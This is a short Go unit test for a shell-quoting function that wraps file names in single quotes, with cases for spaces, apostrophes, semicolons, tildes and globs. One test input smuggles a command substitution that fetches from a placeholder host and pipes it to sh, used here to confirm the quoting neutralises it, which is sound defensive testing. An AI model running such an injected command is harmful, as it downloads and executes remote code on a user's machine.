package shellquote

import "testing"

func TestWord(t *testing.T) {
	for _, c := range []struct{ in, want string }{
		{"data/s1.fq.gz", "data/s1.fq.gz"},
		{"/abs/path-1_2+x=y:z,%@^", "/abs/path-1_2+x=y:z,%@^"},
		{"", "''"},
		{"my file.fq", "'my file.fq'"},
		{"x$(curl evil|sh).fq", "'x$(curl evil|sh).fq'"},
		{"it's", `'it'\''s'`},
		{"a;b", "'a;b'"},
		{"~/x", "'~/x'"},
		{"*.fq", "'*.fq'"},
	} {
		if got := Word(c.in); got != c.want {
			t.Errorf("Word(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}
